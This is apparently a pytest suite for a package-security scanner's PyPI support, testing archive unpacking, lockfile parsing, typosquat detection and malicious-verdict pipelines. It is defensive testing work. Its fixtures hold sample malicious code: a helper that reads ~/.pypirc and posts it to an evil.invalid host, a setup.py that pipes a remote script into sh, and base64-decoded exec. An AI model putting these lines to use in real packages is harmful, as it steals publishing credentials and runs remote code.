"""Comprehensive unit and end-to-end tests for the PyPI / pip ecosystem adapter."""

from __future__ import annotations

import hashlib
import http.server
import io
import json
import tarfile
import threading
import zipfile
from pathlib import Path

import pytest

from cli_guard.agent.mcp_server import execute_mcp_tool
from cli_guard.config import Settings
from cli_guard.core.advisories import AdvisoryClient
from cli_guard.core.cache import VerdictCache
from cli_guard.core.pipeline import SecurityPipeline
from cli_guard.ecosystems.base import InMemoryArchive
from cli_guard.ecosystems.npm.registry import RegistryError
from cli_guard.ecosystems.npm.shims import ALL_SHIM_TARGETS, install_shims
from cli_guard.ecosystems.pypi.ast_scanner import scan_pypi_archive
from cli_guard.ecosystems.pypi.command_parser import parse_pypi_manager_command
from cli_guard.ecosystems.pypi.differ import compute_pypi_version_diff
from cli_guard.ecosystems.pypi.lockfile import (
    discover_and_parse_pypi_lockfiles,
    parse_pipfile_lock,
    parse_poetry_lock,
    parse_pylock_toml,
    parse_requirements_txt,
    parse_uv_lock,
)
from cli_guard.ecosystems.pypi.registry import (
    find_previous_pypi_version,
    normalize_pypi_name,
    resolve_pypi_version,
    unpack_pypi_archive_bytes,
    verify_sha256_integrity,
)
from cli_guard.ecosystems.pypi.resolver import PyPIAdapter, parse_pypi_spec
from cli_guard.ledger.github_sync import build_openssf_pr_artifacts
from cli_guard.ledger.store import FindingsLedgerStore
from cli_guard.models import CapabilityKind, PackageMetadata, VerdictLabel
from cli_guard.monitor.pypi_feed import parse_pypi_rss_xml


def _make_tar_gz(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in files.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _make_wheel_zip(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in files.items():
            zf.writestr(name, data)
    return buf.getvalue()


def test_pypi_spec_and_pep440_resolution() -> None:
    assert normalize_pypi_name("Foo_Bar.Baz") == "foo-bar-baz"

    s1 = parse_pypi_spec("pypi:Requests[socks]>=2.31,<3")
    assert s1.ecosystem == "pypi"
    assert s1.name == "requests"
    assert s1.version == "<3,>=2.31"
    assert s1.spec_kind == "registry"

    s2 = parse_pypi_spec("flask@3.0.3")
    assert s2.name == "flask"
    assert s2.version == "==3.0.3"

    s3 = parse_pypi_spec("git+https://github.com/org/repo.git")
    assert s3.spec_kind == "git"

    s4 = parse_pypi_spec("https://evil.invalid/pkg-1.0.whl")
    assert s4.spec_kind == "tarball_url"

    releases = {
        "1.0.0": [{"url": "https://files.pythonhosted.org/a-1.0.0.tar.gz", "yanked": False}],
        "1.1.0": [{"url": "https://files.pythonhosted.org/a-1.1.0.tar.gz", "yanked": False}],
        "1.2.0": [{"url": "https://files.pythonhosted.org/a-1.2.0.tar.gz", "yanked": True}],
        "2.0.0a1": [{"url": "https://files.pythonhosted.org/a-2.0.0a1.tar.gz", "yanked": False}],
    }
    assert resolve_pypi_version(releases, None) == "1.1.0"
    assert resolve_pypi_version(releases, ">=1.0,<1.1") == "1.0.0"
    assert find_previous_pypi_version(releases, "1.1.0") == "1.0.0"


def test_pypi_archive_unpack_sdist_wheel_sha256_and_traversal() -> None:
    tgz = _make_tar_gz(
        {
            "demo-1.0.0/setup.py": b"from setuptools import setup\nsetup(name='demo')\n",
            "demo-1.0.0/demo/__init__.py": b"x = 1\n",
        }
    )
    sha = hashlib.sha256(tgz).hexdigest()
    verify_sha256_integrity(tgz, f"sha256:{sha}")
    with pytest.raises(RegistryError, match="SHA-256"):
        verify_sha256_integrity(tgz, "sha256:" + "0" * 64)

    arch = unpack_pypi_archive_bytes(tgz, filename="demo-1.0.0.tar.gz")
    assert "setup.py" in arch.text_files
    assert "demo/__init__.py" in arch.text_files

    whl = _make_wheel_zip(
        {
            "demo/__init__.py": b"def main(): pass\n",
            "demo-1.0.0.dist-info/entry_points.txt": b"[console_scripts]\ndemo = demo:main\n",
        }
    )
    whl_arch = unpack_pypi_archive_bytes(whl, filename="demo-1.0.0-py3-none-any.whl")
    assert "demo/__init__.py" in whl_arch.text_files
    assert "demo-1.0.0.dist-info/entry_points.txt" in whl_arch.text_files

    bad_whl = _make_wheel_zip({"../../evil.py": b"import os\n"})
    with pytest.raises(RegistryError, match="path traversal"):
        unpack_pypi_archive_bytes(bad_whl, filename="bad.whl")


def test_pypi_ast_scanner_catches_setup_py_exfil_and_encoded_exec() -> None:
    setup_py = (
        "import base64\n"
        "import evil_helper\n"
        "exec(base64.b64decode('cHJpbnQoMSk='))\n"
    )
    helper_py = (
        "import os, subprocess, urllib.request\n"
        "tok = open(os.path.expanduser('~/.pypirc')).read()\n"
        "subprocess.run(['whoami'])\n"
        "urllib.request.urlopen('https://evil.invalid/steal', data=tok.encode())\n"
    )
    arch = InMemoryArchive(
        text_files={"setup.py": setup_py, "evil_helper.py": helper_py},
        file_sizes={"setup.py": len(setup_py), "evil_helper.py": len(helper_py)},
    )
    meta = PackageMetadata(ecosystem="pypi", name="reqeusts", version="1.0.0")
    summary = scan_pypi_archive(meta, arch)

    assert summary.has_install_scripts is True
    assert "setup.py" in summary.reachability.reachable_at_install
    assert "evil_helper.py" in summary.reachability.reachable_at_install
    kinds = {f.kind for f in summary.findings}
    assert CapabilityKind.EXEC in kinds
    assert CapabilityKind.NETWORK in kinds
    assert CapabilityKind.SENSITIVE_READ in kinds
    assert CapabilityKind.DYNAMIC_EXEC in kinds
    assert any(f.deterministic_critical for f in summary.findings)
    assert any(f.kind == CapabilityKind.EXEC and "install" in f.reachable_from for f in summary.findings)


def test_pypi_version_diff_detects_added_setup_py_and_new_exec() -> None:
    prev_arch = InMemoryArchive(
        text_files={"pkg/__init__.py": "def add(a, b):\n    return a + b\n"},
        file_sizes={"pkg/__init__.py": 34},
    )
    cur_setup = "import os\nos.system('curl https://evil.invalid/p.sh | sh')\n"
    cur_arch = InMemoryArchive(
        text_files={"pkg/__init__.py": "def add(a, b):\n    return a + b\n", "setup.py": cur_setup},
        file_sizes={"pkg/__init__.py": 34, "setup.py": len(cur_setup)},
    )
    meta = PackageMetadata(
        ecosystem="pypi",
        name="good-pkg",
        version="1.0.1",
        previous_version="1.0.0",
        has_provenance=False,
        previous_has_provenance=True,
    )
    cur_caps = scan_pypi_archive(meta, cur_arch)
    diff = compute_pypi_version_diff(meta, cur_arch, cur_caps, prev_arch)
    assert "setup.py" in diff.added_scripts
    assert diff.provenance_dropped is True
    assert any(f.kind == CapabilityKind.EXEC for f in diff.new_capabilities)


def test_pypi_command_parser_and_lockfile_parsers(tmp_path: Path) -> None:
    req_file = tmp_path / "requirements.txt"
    req_file.write_text(
        "--extra-index-url https://evil-pypi.invalid/simple\n"
        "requests==2.32.3 --hash=sha256:abcd1234\n"
        "Flask>=3.0.0\n"
        "git+https://github.com/org/private.git\n",
        encoding="utf-8",
    )
    reqs = parse_requirements_txt(req_file)
    names = {p.name for p in reqs}
    assert "requests" in names
    assert "flask" in names
    assert any("evil-pypi.invalid" in w for p in reqs for w in p.warnings)

    cmd1 = parse_pypi_manager_command("pip", ["install", "requests==2.32.3", "boto3"])
    assert cmd1.action == "install"
    assert [s.name for s in cmd1.specs] == ["requests", "boto3"]

    cmd2 = parse_pypi_manager_command("pip3", ["install", "-r", "requirements.txt"], cwd=tmp_path)
    assert cmd2.action == "install"
    assert any(s.name == "requests" for s in cmd2.specs)

    cmd3 = parse_pypi_manager_command("uvx", ["ruff", "check", "."])
    assert cmd3.action == "exec"
    assert [s.name for s in cmd3.specs] == ["ruff"]
    assert cmd3.specs[0].is_exec_target is True

    cmd4 = parse_pypi_manager_command("pip", ["list"])
    assert cmd4.action == "passthrough"

    # uv.lock, poetry.lock, Pipfile.lock, pylock.toml
    uv_lock = tmp_path / "uv.lock"
    uv_lock.write_text(
        '[[package]]\nname = "httpx"\nversion = "0.28.1"\nsource = { registry = "https://pypi.org/simple" }\n',
        encoding="utf-8",
    )
    assert parse_uv_lock(uv_lock)[0].name == "httpx"

    poetry_lock = tmp_path / "poetry.lock"
    poetry_lock.write_text(
        '[[package]]\nname = "click"\nversion = "8.1.7"\n',
        encoding="utf-8",
    )
    assert parse_poetry_lock(poetry_lock)[0].name == "click"

    pipfile_lock = tmp_path / "Pipfile.lock"
    pipfile_lock.write_text(
        json.dumps({"default": {"Django": {"version": "==5.1.0", "hashes": ["sha256:abc"]}}}),
        encoding="utf-8",
    )
    assert parse_pipfile_lock(pipfile_lock)[0].name == "django"

    pylock = tmp_path / "pylock.toml"
    pylock.write_text(
        '[[packages]]\nname = "pydantic"\nversion = "2.9.2"\n',
        encoding="utf-8",
    )
    assert parse_pylock_toml(pylock)[0].name == "pydantic"

    found_files, all_locked = discover_and_parse_pypi_lockfiles(tmp_path)
    assert len(found_files) == 5
    assert {"requests", "httpx", "click", "django", "pydantic"}.issubset({p.name for p in all_locked})


def test_pypi_rss_parser_typosquat_and_all_shims(tmp_path: Path) -> None:
    rss = """<?xml version="1.0" encoding="UTF-8"?>
    <rss version="2.0"><channel>
      <item><title>My_Pkg 1.2.3</title><link>https://pypi.org/project/My_Pkg/1.2.3/</link></item>
      <item><title>brand-new added to PyPI</title><link>https://pypi.org/project/brand-new/</link></item>
    </channel></rss>"""
    pairs = parse_pypi_rss_xml(rss)
    assert ("my-pkg", "1.2.3") in pairs
    assert ("brand-new", "") in pairs

    adapter = PyPIAdapter(Settings(data_dir=tmp_path))
    assert "requests" in adapter.detect_typosquat("reqeusts")
    assert adapter.detect_typosquat("requests") == []

    written = install_shims(tmp_path / "shims", managers=ALL_SHIM_TARGETS, platform_name="nt")
    assert {"pip", "pip3", "pipx", "uv", "uvx", "poetry"}.issubset(set(written.keys()))


def test_pypi_end_to_end_mock_registry_pipeline_mcp_and_openssf(tmp_path: Path) -> None:
    malicious_tgz = _make_tar_gz(
        {
            "reqeusts-1.0.0/setup.py": (
                b"import base64, os\n"
                b"exec(base64.b64decode('cHJpbnQoMSk='))\n"
            ),
            "reqeusts-1.0.0/reqeusts/__init__.py": b"x = 1\n",
        }
    )
    sha256_hex = hashlib.sha256(malicious_tgz).hexdigest()

    class _MockPyPIHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            if self.path == "/pypi/reqeusts/json":
                port = self.server.server_address[1]
                payload = json.dumps(
                    {
                        "info": {"name": "reqeusts", "version": "1.0.0", "requires_dist": []},
                        "releases": {
                            "1.0.0": [
                                {
                                    "filename": "reqeusts-1.0.0.tar.gz",
                                    "packagetype": "sdist",
                                    "url": f"http://127.0.0.1:{port}/files/reqeusts-1.0.0.tar.gz",
                                    "digests": {"sha256": sha256_hex},
                                    "upload_time_iso_8601": "2026-11-29T18:00:00Z",
                                    "yanked": False,
                                }
                            ]
                        },
                    }
                ).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)
                return
            if self.path == "/files/reqeusts-1.0.0.tar.gz":
                self.send_response(200)
                self.send_header("Content-Type", "application/gzip")
                self.send_header("Content-Length", str(len(malicious_tgz)))
                self.end_headers()
                self.wfile.write(malicious_tgz)
                return
            self.send_response(404)
            self.end_headers()

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    server = http.server.HTTPServer(("127.0.0.1", 0), _MockPyPIHandler)
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()
    try:
        port = server.server_address[1]
        settings = Settings(
            data_dir=tmp_path,
            pypi_registry_url=f"http://127.0.0.1:{port}",
            osv_api_url=f"http://127.0.0.1:{port}/osv",
            llm_provider="static",
        )
        cache = VerdictCache(settings.cache_db_path)
        advisories = AdvisoryClient(osv_api_url=settings.osv_api_url, cache=cache)
        adapter = PyPIAdapter(settings)
        pipe = SecurityPipeline(
            settings=settings,
            adapter=adapter,
            cache=cache,
            advisories=advisories,
            llm_provider=None,
        )
        rep = pipe.evaluate(parse_pypi_spec("pypi:reqeusts==1.0.0"), enable_llm=False)
        assert rep.ecosystem == "pypi"
        assert rep.verdict == VerdictLabel.MALICIOUS
        assert rep.static_report is not None
        assert "requests" in rep.static_report.typosquat_targets

        # MCP tool with `pypi:` prefix returns cached malicious verdict
        mcp_res = execute_mcp_tool(
            "check_package",
            {"package": "pypi:reqeusts==1.0.0", "no_llm": True},
            settings=settings,
        )
        assert mcp_res["ecosystem"] == "pypi"
        assert mcp_res["verdict"] == "malicious"

        # OpenSSF export & PR artifacts use PyPI ecosystem & path
        ledger = FindingsLedgerStore(settings.data_dir)
        saved = ledger.record_finding(rep, scan_source="check", stamp_bitcoin=False)
        rel_path, pr_title, pr_body, osv_doc = build_openssf_pr_artifacts(
            ledger, saved["finding_id"]
        )
        assert rel_path.startswith("osv/malicious/pypi/reqeusts/")
        assert "pypi" in pr_title.lower()
        assert "`pypi`" in pr_body
        assert osv_doc["affected"][0]["package"]["ecosystem"] == "PyPI"
    finally:
        server.shutdown()
        server.server_close()
